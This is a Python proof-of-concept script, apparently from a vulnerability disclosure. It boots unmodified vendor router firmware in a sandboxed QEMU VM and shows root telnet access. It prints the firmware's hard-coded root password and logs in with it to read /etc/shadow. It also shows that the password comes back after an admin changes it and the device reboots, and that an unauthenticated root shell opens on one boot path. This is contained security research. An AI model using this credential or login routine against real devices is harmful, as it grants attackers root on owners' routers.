#!/usr/bin/env python3
"""B10-24 PoC: boot the unmodified vendor rootfs on QEMU Malta and test the hard-coded root
credential on the firmware's own telnetd (tcp/23).

usage: poc_vm.py --work <dir> --out <dir> --stage mac|nomac --kernel <vmlinux>

stage mac   : normal boot path (board MAC data supplied, as on a real board). Logs in on
              telnetd as root with the password hard-coded in etc/init.d/configinit:35, runs a
              wrong-password control, changes the password the way an admin would, reboots the
              VM and shows that the hard-coded password is active again.
stage nomac : the invalid-MAC branch of S98configinit (lines 42-58) -> `telnetd -l /bin/sh`.

Only 127.0.0.1 host-forwarded ports are used; QEMU networking is `restrict=on`.
"""
import argparse
import datetime
import json
import shlex
import socket
import subprocess
import sys
import time
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parent))
import telnet_client as tc  # noqa: E402

PW = '476t*_f0%g09y'            # etc/init.d/configinit:35  (do not change)
ADMIN_PW = 'B10-24-Admin-Set-Pw-2026'   # what an admin sets in stage 3
IP = '192.168.188.253'          # default LAN address (etc_ro/defconfig/def_lan.conf:6)


def stamp():
    return datetime.datetime.now().astimezone().isoformat(timespec='seconds')


def info(*a):
    print(stamp(), *a, flush=True)


def free_port():
    with socket.socket() as s:
        s.bind(('127.0.0.1', 0))
        return s.getsockname()[1]


class VM:
    def __init__(self, work, out, stage, kernel):
        self.work, self.out, self.stage = Path(work), Path(out), stage
        self.d = self.out / stage
        self.d.mkdir(parents=True, exist_ok=True)
        self.p80, self.p23 = free_port(), free_port()
        self.p = None
        self.t0 = None
        net = ('user,id=n0,restrict=on,ipv6=off,net=192.168.188.0/24,host=192.168.188.1,'
               'hostfwd=tcp:127.0.0.1:%d-%s:80,hostfwd=tcp:127.0.0.1:%d-%s:23'
               % (self.p80, IP, self.p23, IP))
        self.cmd = ['/usr/bin/qemu-system-mips', '-name', 'B10-24-' + stage,
                    '-machine', 'malta', '-cpu', '24Kf', '-accel', 'tcg', '-m', '256', '-smp', '1',
                    '-no-user-config', '-nodefaults', '-display', 'none', '-monitor', 'none',
                    '-serial', 'file:' + str(self.d / 'console.log'),
                    '-serial', 'file:' + str(self.d / 'observer.log'),
                    '-kernel', str(kernel), '-initrd', str(self.work / 'system.cpio.gz'),
                    '-append', 'console=ttyS0,115200 rdinit=/lab/init rootfstype=ramfs '
                               'loglevel=7 panic=-1 b10mode=' + stage,
                    '-netdev', net,
                    '-device', 'pcnet,netdev=n0,mac=52:54:00:10:24:01']
        (self.d / 'qemu.cmd').write_text(shlex.join(self.cmd) + '\n')

    def ours(self):
        p = subprocess.run(['pgrep', '-a', 'qemu-system'], capture_output=True, text=True)
        return [x for x in p.stdout.splitlines() if '-name B10-24-' in x]

    def start(self):
        if self.ours():
            sys.exit('a B10-24 VM is already running: %s' % self.ours())
        self.err = (self.d / 'qemu.stderr').open('wb')
        self.p = subprocess.Popen(self.cmd, stdin=subprocess.DEVNULL,
                                  stdout=subprocess.DEVNULL, stderr=self.err)
        self.t0 = time.monotonic()
        info('started qemu pid', self.p.pid, 'host ports: http', self.p80, 'telnet', self.p23)

    def count(self, marker):
        try:
            return (self.d / 'observer.log').read_bytes().count(marker)
        except FileNotFoundError:
            return 0

    def wait(self, marker, n, timeout):
        """Seconds since VM start when the n-th `marker` was seen in observer.log, else None."""
        while time.monotonic() - self.t0 < timeout:
            if self.count(marker) >= n:
                return round(time.monotonic() - self.t0, 1)
            if self.p.poll() is not None:
                return None
            time.sleep(0.5)
        return None

    def stop(self):
        if self.p is None:
            return
        if self.p.poll() is None:
            self.p.terminate()
            try:
                self.p.wait(timeout=8)
            except subprocess.TimeoutExpired:
                self.p.kill()
                self.p.wait()
        self.err.close()
        info('stopped qemu pid', self.p.pid, 'exit', self.p.returncode, 'remaining', self.ours())


def connect(vm, name):
    tr = tc.Transcript(vm.d / (name + '.log'))
    tr.note('%s stage=%s host 127.0.0.1:%d -> guest %s:23 (telnetd)' % (stamp(), vm.stage, vm.p23, IP))
    return tr, tc.Telnet('127.0.0.1', vm.p23, tr)


def shell_id(t, tr, extra=()):
    out, rc = t.cmd('id')
    ok = out is not None and b'uid=0(root)' in out
    tr.note('id -> rc=%s %s' % (rc, (out or b'').decode('latin1').strip().replace('\r\n', ' | ')))
    for c in extra:
        out, rc = t.cmd(c)
        tr.note('rc=%s : %s' % (rc, c))
    return ok


def try_login(vm, name, user, password, label, extra=()):
    """Returns 'shell' | 'rejected' | 'noanswer'. Transcript goes to <name>.log."""
    tr, t = connect(vm, name)
    try:
        r = tc.login(t, user, password)
        if r is None:
            res = 'noanswer'
        elif r is False:
            res = 'rejected'
            tr.note('RESULT: %s -> "Login incorrect" (rejected)' % label)
        else:
            ok = shell_id(t, tr, extra)
            res = 'shell' if ok else 'shell-unverified'
            tr.note('RESULT: %s -> root shell (uid=0)' % label if ok else 'RESULT: shell prompt, id failed')
    except tc.Closed as e:
        tr.note('closed: %s' % e)
        res = 'closed'
    tr.close()
    t.close()
    return res


def stage_mac(vm):
    res = {}
    res['probe_now_s'] = vm.wait(b'[lab] PROBE_NOW', 1, 150)
    info('PROBE_NOW #1 at', res['probe_now_s'], 's')
    if res['probe_now_s'] is None:
        return res
    http = subprocess.run(['curl', '-q', '--noproxy', '*', '-sS', '--max-time', '8', '-o', '/dev/null',
                           '-w', '%{http_code} %{size_download}', 'http://127.0.0.1:%d/' % vm.p80],
                          capture_output=True, text=True)
    res['http_get_root'] = http.stdout.strip() or http.stderr.strip()
    info('GET / ->', res['http_get_root'])

    # 1. the hard-coded credential as shipped in etc/init.d/configinit:35
    res['login_hardcoded'] = try_login(
        vm, '1_login_hardcoded', 'root', PW, 'root / hard-coded password',
        extra=['head -1 /etc/shadow', 'uname -r', 'cat /etc/openwrt_release | head -3',
               'grep -n chpasswd.sh /etc/init.d/configinit', 'ls -l /etc/rc.d/S98configinit',
               'netstat -lnt | grep ":23 "'])
    info('login root / hard-coded ->', res['login_hardcoded'])

    # 2. control: a wrong password is refused (the daemon really authenticates)
    res['login_wrong'] = try_login(vm, '2_login_wrong_control', 'root', PW + 'x', 'root / wrong password')
    info('login root / wrong ->', res['login_wrong'])

    # 3. an admin changes the root password, the device is rebooted
    tr, t = connect(vm, '3_admin_change_and_reboot')
    res['admin_change'] = 'not done'
    try:
        if tc.login(t, 'root', PW):
            shell_id(t, tr)
            out, _ = t.cmd('head -1 /etc/shadow')
            res['shadow_before'] = (out or b'').decode('latin1').strip().split('\r\n')[-1]
            out, rc = t.cmd("echo 'root:%s' | chpasswd" % ADMIN_PW)
            out, _ = t.cmd('head -1 /etc/shadow')
            res['shadow_after_change'] = (out or b'').decode('latin1').strip().split('\r\n')[-1]
            tr.note('RESULT: admin ran chpasswd rc=%s; shadow root line changed: %s'
                    % (rc, res['shadow_before'] != res['shadow_after_change']))
            res['admin_change'] = 'changed'
        tc.logout(t)
    except tc.Closed:
        pass
    tr.close()
    t.close()
    if res['admin_change'] == 'changed':
        res['login_admin_pw'] = try_login(vm, '3a_login_admin_pw', 'root', ADMIN_PW, 'root / admin password',
                                          extra=['head -1 /etc/shadow'])
        res['login_hardcoded_after_change'] = try_login(
            vm, '3b_login_hardcoded_after_change', 'root', PW, 'root / hard-coded password after admin change')
        info('admin pw ->', res['login_admin_pw'], '| hard-coded after change ->',
             res['login_hardcoded_after_change'])
        tr, t = connect(vm, '3c_reboot')
        try:
            if tc.login(t, 'root', ADMIN_PW):
                shell_id(t, tr)
                t.send('reboot -f\r\n')
                tr.note('SENT reboot -f at %s' % stamp())
                t.drain(5.0)
        except tc.Closed:
            pass
        tr.close()
        t.close()
        res['reboot_observer_restarted_s'] = vm.wait(b'[lab] observer started', 2, 240)
        res['probe_now_2_s'] = vm.wait(b'[lab] PROBE_NOW', 2, 300)
        info('reboot: observer restarted at', res['reboot_observer_restarted_s'], 's; PROBE_NOW #2 at',
             res['probe_now_2_s'], 's')
        if res['probe_now_2_s']:
            res['login_hardcoded_after_reboot'] = try_login(
                vm, '3d_login_hardcoded_after_reboot', 'root', PW, 'root / hard-coded password after reboot',
                extra=['head -1 /etc/shadow', 'cat /proc/uptime'])
            res['login_admin_pw_after_reboot'] = try_login(
                vm, '3e_login_admin_pw_after_reboot', 'root', ADMIN_PW, 'root / admin password after reboot')
            info('after reboot: hard-coded ->', res['login_hardcoded_after_reboot'],
                 '| admin pw ->', res['login_admin_pw_after_reboot'])
    return res


def stage_nomac(vm):
    res = {}
    res['probe_now_s'] = vm.wait(b'[lab] PROBE_NOW', 1, 200)
    info('PROBE_NOW #1 at', res['probe_now_s'], 's')
    if res['probe_now_s'] is None:
        return res
    tr, t = connect(vm, '1_no_login_shell')
    try:
        banner = t.drain(3.0)
        tr.note('first 3 s without sending anything: %r' % banner[:200])
        t.buf = b''
        ok = shell_id(t, tr, extra=['cat /proc/uptime', 'head -1 /etc/shadow',
                                    "ps w | grep -E 'telnetd|configinit|checkmac'",
                                    'grep -n "telnetd" /etc/init.d/configinit',
                                    'cat /var/macaddr.conf; ls -l /dev/mtdblock5'])
        res['shell_without_login'] = 'root shell, no login asked' if ok else 'failed'
        tr.note('RESULT: %s' % res['shell_without_login'])
    except tc.Closed as e:
        tr.note('closed: %s' % e)
        res['shell_without_login'] = 'closed'
    tr.close()
    t.close()
    info('no-login shell ->', res['shell_without_login'])
    return res


def main():
    def on_term(*_):
        raise SystemExit('terminated by signal')      # finally: vm.stop() still runs
    import signal
    signal.signal(signal.SIGTERM, on_term)
    signal.signal(signal.SIGHUP, on_term)
    ap = argparse.ArgumentParser()
    ap.add_argument('--work', required=True)
    ap.add_argument('--out', required=True)
    ap.add_argument('--stage', choices=['mac', 'nomac'], required=True)
    ap.add_argument('--kernel', required=True)
    a = ap.parse_args()
    vm = VM(a.work, a.out, a.stage, a.kernel)
    vm.start()
    try:
        res = stage_mac(vm) if a.stage == 'mac' else stage_nomac(vm)
    finally:
        vm.stop()
    res['stage'] = a.stage
    res['qemu_pid'] = vm.p.pid
    res['host_ports'] = {'http': vm.p80, 'telnet': vm.p23}
    res['guest_ip'] = IP
    res['finished'] = stamp()
    (vm.d / 'summary.json').write_text(json.dumps(res, indent=2) + '\n')
    info('summary', json.dumps(res))


if __name__ == '__main__':
    main()
